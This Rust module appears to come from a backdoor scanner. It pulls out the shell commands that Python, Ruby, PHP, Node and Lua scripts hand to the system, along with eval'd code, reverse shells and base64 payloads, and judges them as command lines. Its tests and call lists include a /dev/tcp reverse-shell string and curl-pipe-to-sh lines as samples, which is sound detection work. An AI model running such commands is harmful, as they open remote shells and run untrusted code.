//! What scripts in other languages than the shell do that only a backdoor does, read as
//! [`super::scripts`] reads the shell's: the command texts a script hands to the system (Python's
//! `os.system`, `os.popen` and `subprocess`, Ruby's `system` and backquotes, PHP's `shell_exec`,
//! Node's `child_process`, Lua's `os.execute`) are judged as command lines, as Perl's lines are;
//! and a shell tied to a network connection is a reverse shell ([`super::reverse_shells`]).

use super::decoded::Decoded;
use super::script_tokens::{tokens, Kind, Tok};
use crate::finding::Severity;
use crate::modules::common::analyze_command;
use crate::modules::ScanCtx;
use std::collections::HashMap;

pub(super) use crate::modules::common::joined_lines;

/// The languages of scripts that are judged by what they hold.
#[derive(Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Debug)]
pub(super) enum Language {
    Shell,
    Python,
    Perl,
    Ruby,
    Php,
    Node,
    Lua,
}

/// The interpreters named in a `#!` line, by language.
const INTERPRETERS: [(&str, Language); 13] = [
    ("sh", Language::Shell),
    ("bash", Language::Shell),
    ("dash", Language::Shell),
    ("zsh", Language::Shell),
    ("ash", Language::Shell),
    ("busybox", Language::Shell),
    ("python", Language::Python),
    ("perl", Language::Perl),
    ("ruby", Language::Ruby),
    ("php", Language::Php),
    ("lua", Language::Lua),
    ("node", Language::Node),
    ("nodejs", Language::Node),
];

/// The language an interpreter of this name reads, whatever its version: `python3.13`, `php8.4`.
pub(super) fn named(interpreter: &str) -> Option<Language> {
    let stem = interpreter.trim_end_matches(|c: char| c.is_ascii_digit() || c == '.');
    INTERPRETERS.iter().find(|(n, _)| *n == stem || *n == interpreter).map(|(_, language)| *language)
}

/// File endings that name the language of a script without a `#!` line.
const ENDINGS: [(&str, Language); 8] = [
    (".py", Language::Python),
    (".pl", Language::Perl),
    (".rb", Language::Ruby),
    (".php", Language::Php),
    (".js", Language::Node),
    (".mjs", Language::Node),
    (".cjs", Language::Node),
    (".lua", Language::Lua),
];

/// The language of a script: that of the interpreter the command gives it to (`by`), which reads the
/// file whatever stands in it, else from its first line (`#!`, or PHP's `<?php`) or its name. `Ok`,
/// or `Err` with the interpreter a `#!` line names that no rule reads.
pub(super) fn language(path: &str, text: &str, by: Option<Language>) -> Result<Language, String> {
    let first = text.lines().next().unwrap_or("");
    // perl alone hands a script over to another interpreter that its first line names
    let handed_on = by == Some(Language::Perl) && first.starts_with("#!") && !first.contains("perl");
    if let Some(by) = by.filter(|_| !handed_on) {
        return Ok(by);
    }
    if let Some(rest) = first.strip_prefix("#!") {
        let words: Vec<&str> = rest.split_whitespace().collect();
        // `#!/usr/bin/env ruby`: the interpreter is the word after env (and its options)
        let mut named =
            words.iter().map(|w| crate::procinfo::basename(w)).filter(|w| *w != "env" && !w.starts_with('-'));
        let Some(name) = named.next() else { return Err(rest.trim().to_string()) };
        return self::named(name).ok_or_else(|| name.to_string());
    }
    if first.trim_start().starts_with("<?php") {
        return Ok(Language::Php);
    }
    // a file without `#!` that is run as it is, is run by /bin/sh; its name is a hint
    Ok(ENDINGS.iter().find(|(ending, _)| path.ends_with(ending)).map_or(Language::Shell, |(_, l)| *l))
}

/// The calls of each language that hand a text to the system's shell, or run a program it names.
pub(super) fn command_calls(language: Language) -> &'static [&'static str] {
    match language {
        Language::Python => &[
            "os.system",
            "os.popen",
            "subprocess.run",
            "subprocess.call",
            "subprocess.popen",
            "subprocess.check_output",
            "subprocess.check_call",
            "subprocess.getoutput",
            "subprocess.getstatusoutput",
            "commands.getoutput",
        ],
        Language::Ruby => {
            &["system", "exec", "spawn", "io.popen", "open3.popen3", "open3.capture2", "open3.capture3", "%x", "`"]
        }
        Language::Php => &["system", "exec", "shell_exec", "passthru", "popen", "proc_open", "pcntl_exec", "`"],
        Language::Node => &["exec", "execsync", "spawn", "spawnsync", "execfile", "execfilesync"],
        Language::Lua => &["os.execute", "io.popen"],
        Language::Shell | Language::Perl => &[],
    }
}

/// The longest command text that is judged whole, and how much command text one script may hand out
/// (a name that stands for a text may be used many times).
pub(super) const COMMAND_BYTES: usize = 64 * 1024;
pub(super) const COMMANDS_BYTES: usize = 2 * 1024 * 1024;
/// How many of a script's serious commands are kept.
const ISSUES_KEPT: usize = 50;
/// Code given as a text to `eval` is read this far down.
const EVAL_STEPS: usize = 2;

/// The calls that run a text as code of the same language.
pub(super) fn code_calls(language: Language) -> &'static [&'static str] {
    match language {
        Language::Python | Language::Node => &["exec", "eval"],
        Language::Ruby => &["eval"],
        Language::Php => &["eval", "assert"],
        Language::Lua => &["load", "loadstring"],
        Language::Shell | Language::Perl => &[],
    }
}

fn calls_and_words(language: Language) -> Vec<&'static str> {
    let words = super::reverse_shells::known_words(language);
    let received = super::received::known_words(language);
    let decoders = super::decoded::known_words(language);
    let calls = command_calls(language).iter().chain(code_calls(language)).copied();
    calls.chain(words).chain(received).chain(decoders).collect()
}

/// The words the reading of scripts knows, by the ending of a file in that language: for a test that
/// repeats each of them.
pub fn known_calls() -> Vec<(&'static str, Vec<&'static str>)> {
    use Language::{Lua, Node, Php, Python, Ruby};
    [(".py", Python), (".rb", Ruby), (".php", Php), (".js", Node), (".lua", Lua)]
        .into_iter()
        .map(|(ending, l)| (ending, calls_and_words(l)))
        .collect()
}

/// The text a string stands for: its escapes read (`\\n` ends a line), at most
/// [`COMMAND_BYTES`] of it, and whether there was more.
pub(super) fn unescaped(raw: &str) -> (String, bool) {
    let mut out = String::new();
    let mut chars = raw.chars();
    while let Some(c) = chars.next() {
        if out.len() >= COMMAND_BYTES {
            return (out, true);
        }
        match c {
            '\\' => match chars.next() {
                Some('n') => out.push('\n'),
                Some('t') => out.push(' '),
                // a line that goes on in the next one
                Some('\n') | None => {}
                Some(other) => out.push(other),
            },
            c => out.push(c),
        }
    }
    (out, false)
}

/// Does the word at `i` name one of these calls?
pub(super) fn is_call(toks: &[Tok], i: usize, calls: &[&str], language: Language) -> bool {
    toks[i].word().is_some_and(|word| names_call(toks, i, word, calls, language))
}

/// Is `word`, which the word at `i` stands for, one of these calls?
fn names_call(toks: &[Tok], i: usize, word: &str, calls: &[&str], language: Language) -> bool {
    if word.len() > 64 {
        return false;
    }
    let lower = word.to_ascii_lowercase();
    // the last name of `child.exec`; `$db->exec` and `Db::exec` are a database's
    let member = matches!(language, Language::Node | Language::Ruby);
    let last = if member { lower.rsplit('.').next().unwrap_or(&lower) } else { &lower };
    let named = calls.iter().any(|c| {
        if c.contains('.') {
            lower.strip_suffix(c).is_some_and(|b| b.is_empty() || b.ends_with('.'))
        } else {
            last == *c
        }
    });
    named
        && !i.checked_sub(1).is_some_and(|b| {
            let before = &toks[b];
            (before.is(b'>') || before.is(b':')) && before.at + 1 == toks[i].at
                || matches!(before.word(), Some("function" | "def"))
        })
}

/// A command a script hands to the system: where its call stands, and the text.
pub(super) struct Command {
    at: usize,
    /// The token its call stands at.
    pub token: usize,
    pub text: String,
}

/// What reading the commands of one script gives.
#[derive(Default)]
pub(super) struct Judged {
    pub issues: Vec<(Severity, String, String)>,
    /// Why not all of it was judged.
    pub cut: Option<&'static str>,
}

/// Reads the command texts of one script, in one pass over its tokens.
pub(super) struct Commands<'a> {
    pub toks: Vec<Tok<'a>>,
    pub language: Language,
    /// Names that stand for a text: `$shell = 'uname -a; /bin/sh -i';`.
    pub texts: HashMap<&'a str, &'a str>,
    /// Names that stand for a module or a call: `from os import system as run`, `go = os.execute`.
    pub aliases: HashMap<&'a str, String>,
    /// The command text that may still be read, of all the script's.
    left: usize,
    cut: Option<&'static str>,
}

impl<'a> Commands<'a> {
    pub fn new(text: &'a str, language: Language, inside: bool, left: usize) -> Self {
        Commands {
            toks: tokens(text, language, inside),
            language,
            texts: HashMap::new(),
            aliases: HashMap::new(),
            left,
            cut: None,
        }
    }

    /// Does the word at `i` name one of these calls, by its own name or one it was given?
    fn calls(&self, i: usize, calls: &[&str]) -> bool {
        if is_call(&self.toks, i, calls, self.language) {
            return true;
        }
        super::reverse_shells::full_name(&self.toks, &self.aliases, i)
            .is_some_and(|full| names_call(&self.toks, i, &full, calls, self.language))
    }

    /// Python's names for what the `import` at `i` takes in: a module's (`import subprocess as sp`) or
    /// those of its functions (`from os import system, popen as p`, `from os import *`).
    fn import(&mut self, i: usize) {
        let module = (i > 1 && self.toks[i - 2].word() == Some("from")).then(|| self.toks[i - 1].word()).flatten();
        let mut j = i + 1;
        while let Some(t) = self.toks.get(j) {
            let name = match t.kind {
                Kind::Op(b'(' | b',') => {
                    j += 1;
                    continue;
                }
                Kind::Op(b'*') => {
                    let Some(module) = module else { return };
                    for call in
                        command_calls(self.language).iter().chain(&["socket.socket", "socket.create_connection"])
                    {
                        if let Some(name) = call.strip_prefix(module).and_then(|c| c.strip_prefix('.')) {
                            self.aliases.insert(name, (*call).to_string());
                        }
                    }
                    return;
                }
                Kind::Word(name) if name.len() <= 64 => name,
                _ => return,
            };
            let renamed = self.toks.get(j + 1).filter(|t| t.word() == Some("as")).and(self.toks.get(j + 2));
            let known_as = renamed.and_then(Tok::word).unwrap_or(name);
            if module.is_some() || renamed.is_some() {
                let full = module.map_or_else(|| name.to_string(), |module| format!("{module}.{name}"));
                if full.len() <= 64 {
                    self.aliases.insert(known_as, full);
                }
            }
            j += if renamed.is_some() { 3 } else { 1 };
            // the list goes on after a comma
            if !self.toks.get(j).is_some_and(|t| t.is(b',')) {
                return;
            }
        }
    }

    /// A name that the word at `i` gives to one of these calls itself: `run = os.system`.
    fn name_call(&mut self, i: usize, name: &'a str, calls: &[&str]) {
        let Some(word) = self.toks.get(i + 2).and_then(Tok::word) else { return };
        // `o = __import__("os")`
        if let (true, Some(Kind::Str(module))) = (word == "__import__", self.toks.get(i + 4).map(|t| t.kind)) {
            let whole = self.toks.get(i + 5).is_some_and(|t| t.is(b')')) && module.len() <= 64;
            if whole && self.toks.get(i + 6).and_then(Tok::word).is_none_or(|w| !w.starts_with('.')) {
                self.aliases.insert(name, module.to_string());
            }
            return;
        }
        if !self.toks.get(i + 3).is_some_and(|t| t.is(b'(')) && self.calls(i + 2, calls) {
            self.aliases.insert(name, word.to_string());
        }
    }

    /// The text given to the call at `i`: its strings, those of a list with blanks between them, and
    /// those put together with the language's own sign. A name that stands for a text is that text,
    /// any other `$_`. The look ends at the first thing that is none of these, so no token is read
    /// for two calls.
    fn text_of(&mut self, i: usize) -> Option<String> {
        let toks = &self.toks;
        let name = toks[i].word()?;
        let mut j = i + 1;
        if !toks.get(j)?.is(b'(') {
            // Ruby's and Lua's calls without brackets, and what stands in backquotes
            let bare = matches!(self.language, Language::Ruby | Language::Lua) || name == "`";
            if !(bare && matches!(toks[j].kind, Kind::Str(_)) || self.language == Language::Ruby && formats(&toks[j])) {
                return None;
            }
        }
        let mut out = String::new();
        // whether the next text goes on in the same word, whether the words stand in a list, and
        // whether the last sign asks for another word (a name after none of them is other code)
        let (mut glued, mut list, mut open) = (true, false, true);
        while let Some(t) = toks.get(j) {
            if out.len() >= COMMAND_BYTES.min(self.left) {
                self.cut = Some("its command texts are longer than what is judged");
                break;
            }
            let next_is = |op: u8| toks.get(j + 1).is_some_and(|t| t.is(op));
            let raw = match t.kind {
                Kind::Str(s) => s,
                // a backquoted or `%x` text is one
                Kind::Word(_) if name == "`" || name == "%x" => break,
                Kind::Word("array") if next_is(b'(') => {
                    list = true;
                    j += 2;
                    continue;
                }
                Kind::Word(_) if formats(t) || out.is_empty() && next_is(b'=') => {
                    j += 1;
                    continue;
                }
                // a name where a word of the command may stand, not a later argument of the call
                Kind::Word(w) if !next_is(b'(') && open && (list || glued) => {
                    self.texts.get(w).copied().unwrap_or("$_")
                }
                Kind::Op(op) => {
                    let joins = match self.language {
                        Language::Php => op == b'.',
                        Language::Lua => op == b'.',
                        _ => op == b'+',
                    };
                    // the arguments after the first are words of the command in `spawn("sh", ["-c", …])`
                    // (PHP's `proc_open` and `popen` take the command alone)
                    let more = list
                        || match self.language {
                            Language::Python | Language::Lua => false,
                            Language::Php => name.eq_ignore_ascii_case("pcntl_exec"),
                            _ => true,
                        };
                    match op {
                        b'[' => list = true,
                        b',' if more => glued = false,
                        b'(' | b'=' if out.is_empty() => {}
                        _ if joins => {}
                        _ => break,
                    }
                    open = true;
                    j += 1;
                    continue;
                }
                Kind::Word(_) => break,
            };
            if !glued && !out.is_empty() {
                out.push(' ');
            }
            let (text, more) = unescaped(raw);
            out.push_str(&text);
            if more {
                self.cut = Some("its command texts are longer than what is judged");
            }
            (glued, open) = (true, false);
            if name == "`" || name == "%x" {
                break;
            }
            j += 1;
        }
        self.left = self.left.saturating_sub(out.len());
        (!out.trim().is_empty()).then_some(out)
    }

    /// Each command of the script in turn, and each text it runs as code.
    pub fn each(&mut self, mut command: impl FnMut(Command), mut code: impl FnMut(Command)) {
        let (commands, evals) = (command_calls(self.language), code_calls(self.language));
        for i in 0..self.toks.len() {
            if i % 1024 == 0 && crate::deadline::passed() {
                return;
            }
            let Some(word) = self.toks[i].word() else { continue };
            let assigned = self.toks.get(i + 1).is_some_and(|t| t.is(b'='));
            if let Some(Kind::Str(text)) = self.toks.get(i + 2).map(|t| t.kind).filter(|_| assigned) {
                self.texts.insert(word, text);
                continue;
            }
            if assigned {
                self.name_call(i, word, commands);
            } else if word == "import" && self.language == Language::Python {
                self.import(i);
            }
            let runs_code = self.calls(i, evals);
            let runs_command = self.calls(i, commands);
            if !runs_code && !runs_command {
                continue;
            }
            if self.left == 0 {
                self.cut = Some("it holds more command texts than are judged");
                return;
            }
            let at = self.toks[i].at;
            let Some(text) = self.text_of(i) else { continue };
            // `exec` starts a program in Node and runs code in Python: both are asked where both may be
            if runs_code {
                code(Command { at, token: i, text: text.clone() });
            }
            if runs_command {
                command(Command { at, token: i, text });
            }
        }
    }
}

/// A word that puts its text together before the call gets it: `exec sprintf("…", f)`.
fn formats(t: &Tok) -> bool {
    matches!(t.word(), Some("sprintf" | "format" | "string.format" | "util.format"))
}

/// The line around `at`, at most a few hundred bytes of it: a script may be one line of a megabyte.
pub(super) fn line_at(text: &str, at: usize) -> String {
    const AROUND: usize = 200;
    let (mut from, mut to) = (at.saturating_sub(AROUND), (at + AROUND).min(text.len()));
    while !text.is_char_boundary(from) {
        from -= 1;
    }
    while !text.is_char_boundary(to) {
        to += 1;
    }
    let start = text[from..at].rfind('\n').map_or(from, |n| from + n + 1);
    let end = text[at..to].find('\n').map_or(to, |n| at + n);
    text[start..end].trim().to_string()
}

/// What the command texts of a script give away, judged as command lines: the serious (High and
/// above), as a line in a starter file would be. A path in a temporary folder is a file name in
/// library code, not a program run from there.
pub(super) fn command_text_issues(ctx: &ScanCtx, text: &str, language: Language) -> Judged {
    let mut judged = Judged::default();
    let mut left = COMMANDS_BYTES;
    judge_commands(ctx, text, language, None, 0, &mut left, &mut judged);
    judged
}

/// [`command_text_issues`] for a script, or (`shown`) for a text that a line of it runs as code.
fn judge_commands(
    ctx: &ScanCtx,
    text: &str,
    language: Language,
    shown: Option<&str>,
    step: usize,
    left: &mut usize,
    judged: &mut Judged,
) {
    let network = super::reverse_shells::read(text, language, shown.is_some(), *left);
    let line = |at: usize| shown.map_or_else(|| line_at(text, at), str::to_string);
    judged.issues.extend(network.shell.map(|(severity, why, at)| (severity, why, line(at))));
    if judged.issues.len() < ISSUES_KEPT {
        judged.issues.extend(
            network
                .decoded
                .first()
                .map(|d| (Severity::High, "runs base64-coded text as a command or code".to_string(), line(d.at))),
        );
    }
    let mut reader = Commands::new(text, language, shown.is_some(), *left);
    let (mut found, mut codes) = (Vec::new(), Vec::new());
    reader.each(|command| found.push(command), |code| codes.push(code));
    *left = reader.left;
    judged.cut = judged.cut.or(reader.cut).or(network.cut);
    for Decoded { at, text, code } in network.decoded {
        let Some(text) = text else { continue };
        *left = left.saturating_sub(text.len());
        if code { &mut codes } else { &mut found }.push(Command { at, token: 0, text });
    }
    for command in found {
        let lines: Vec<&str> = command.text.lines().collect();
        for issue in joined_lines(&lines).iter().flat_map(|l| analyze_command(l, ctx.cfg)) {
            let worst = judged.issues.iter().all(|(severity, _, _)| issue.severity > *severity);
            // a file in /tmp that the call names through a variable is data more often than not
            let named_file = issue.reason.starts_with("points to temporary")
                && !["/tmp", "/shm"].iter().any(|place| line(command.at).contains(place));
            if issue.severity >= Severity::High
                && !issue.reason.starts_with("runs from")
                && !named_file
                && (judged.issues.len() < ISSUES_KEPT || worst)
            {
                judged.issues.push((issue.severity, issue.reason, line(command.at)));
            }
        }
    }
    if step < EVAL_STEPS {
        for code in codes {
            if judged.issues.len() >= ISSUES_KEPT {
                break;
            }
            if language == Language::Python {
                let found = super::scripts::python_issues(&code.text);
                judged.issues.extend(found.into_iter().map(|(severity, why, _)| (severity, why, line(code.at))));
            }
            judge_commands(ctx, &code.text, language, Some(&line(code.at)), step + 1, left, judged);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lines_go_on_as_the_shell_reads_them() {
        assert_eq!(joined_lines(&["curl -s http://x/a |", "sh", "echo"]), ["curl -s http://x/a | sh", "echo"]);
        assert_eq!(joined_lines(&["curl -s http://x/a \\", "| sh"]), ["curl -s http://x/a | sh"]);
        assert_eq!(joined_lines(&["a &&", "b ||", "c", "d"]), ["a && b || c", "d"]);
        assert_eq!(joined_lines(&["# a |", "b"]), ["# a |", "b"]);
        // a command that is not finished goes on after blank lines and comments
        assert_eq!(joined_lines(&["a |", "", "  # b", "sh", ""]), ["a | sh", ""]);
        assert_eq!(joined_lines(&["a | # b |", "sh", "a # b |", "c"]), ["a | sh", "a # b |", "c"]);
        // a backslash takes the line end away, and no blank comes in its place
        assert_eq!(joined_lines(&["cu\\", "rl x | s\\", "h"]), ["curl x | sh"]);
        assert_eq!(joined_lines(&["a \\", "", "b"]), ["a", "b"]);
        assert_eq!(joined_lines(&["a \\", "# b \\", "c"]), ["a # b \\", "c"]);
        assert_eq!(joined_lines(&["a\\\\", "b"]), ["a\\\\", "b"]);
        // no comment: inside quotes, a word or an expansion
        assert_eq!(joined_lines(&["echo \"# a\" |", "b"]), ["echo \"# a\" | b"]);
        assert_eq!(joined_lines(&["echo ${a#b} $# |", "b"]), ["echo ${a#b} $# | b"]);
        assert_eq!(joined_lines(&["a\\", "#b |", "c"]), ["a#b | c"]);
    }

    #[test]
    fn the_texts_a_script_hands_to_the_system() {
        let texts = |text: &str, l| {
            let mut out = Vec::new();
            Commands::new(text, l, true, COMMANDS_BYTES).each(|c| out.push(c.text), |_| {});
            out
        };
        assert_eq!(
            texts("os.system(\"bash -i >& /dev/tcp/x/1 0>&1\")", Language::Python),
            ["bash -i >& /dev/tcp/x/1 0>&1"]
        );
        assert_eq!(texts("subprocess.run(['bash', '-c', 'id'])", Language::Python), ["bash -c id"]);
        for text in [
            "from os import system\nsystem('id')",
            "from os import (getcwd,\n  system as s)\ns(\n  'id')",
            "import os as o\no.system('id')",
            "from subprocess import *\nrun('id', shell=True)",
            "import sys, subprocess as sp\nsp.run(\n    'id',\n    shell=True,\n)",
            "run = os.system\nrun('id')",
        ] {
            assert_eq!(texts(text, Language::Python), ["id"], "{text}");
        }
        assert!(texts("from x import system\nsystem('id')\ndef run(a): pass\nrun('a')", Language::Python).is_empty());
        assert_eq!(texts("local go = os.execute\ngo(\n'id')", Language::Lua), ["id"]);
        assert_eq!(texts("system \"ls\"\nx = `id`", Language::Ruby), ["ls", "id"]);
        assert_eq!(texts("$db->exec('DELETE');\nshell_exec('id');", Language::Php), ["id"]);
        assert_eq!(texts("os.execute('id')", Language::Lua), ["id"]);
    }

    #[test]
    fn the_language_of_a_script() {
        assert_eq!(language("/opt/x", "#!/usr/bin/env ruby\n", None), Ok(Language::Ruby));
        assert_eq!(language("/opt/x", "#!/usr/bin/python3.13\n", None), Ok(Language::Python));
        assert_eq!(language("/opt/x.php", "<?php\n", None), Ok(Language::Php));
        assert_eq!(language("/opt/x.js", "const a = 1;\n", None), Ok(Language::Node));
        assert_eq!(language("/opt/x", "echo\n", None), Ok(Language::Shell));
        assert_eq!(language("/opt/x", "#!/usr/bin/tclsh\n", None), Err("tclsh".to_string()));
        // the interpreter the command names reads the file, whatever it holds
        assert_eq!(language("/opt/x.js", "#!/usr/bin/node\n", named("dash")), Ok(Language::Shell));
        assert_eq!(language("/opt/x.sh", "#!/bin/sh\n", named("python3.13")), Ok(Language::Python));
        assert_eq!(language("/opt/x", "a\n", named("nodejs")), Ok(Language::Node));
        // perl reads the first line and starts the shell it names
        assert_eq!(language("/opt/x", "#!/bin/sh\n", named("perl")), Ok(Language::Shell));
    }
}
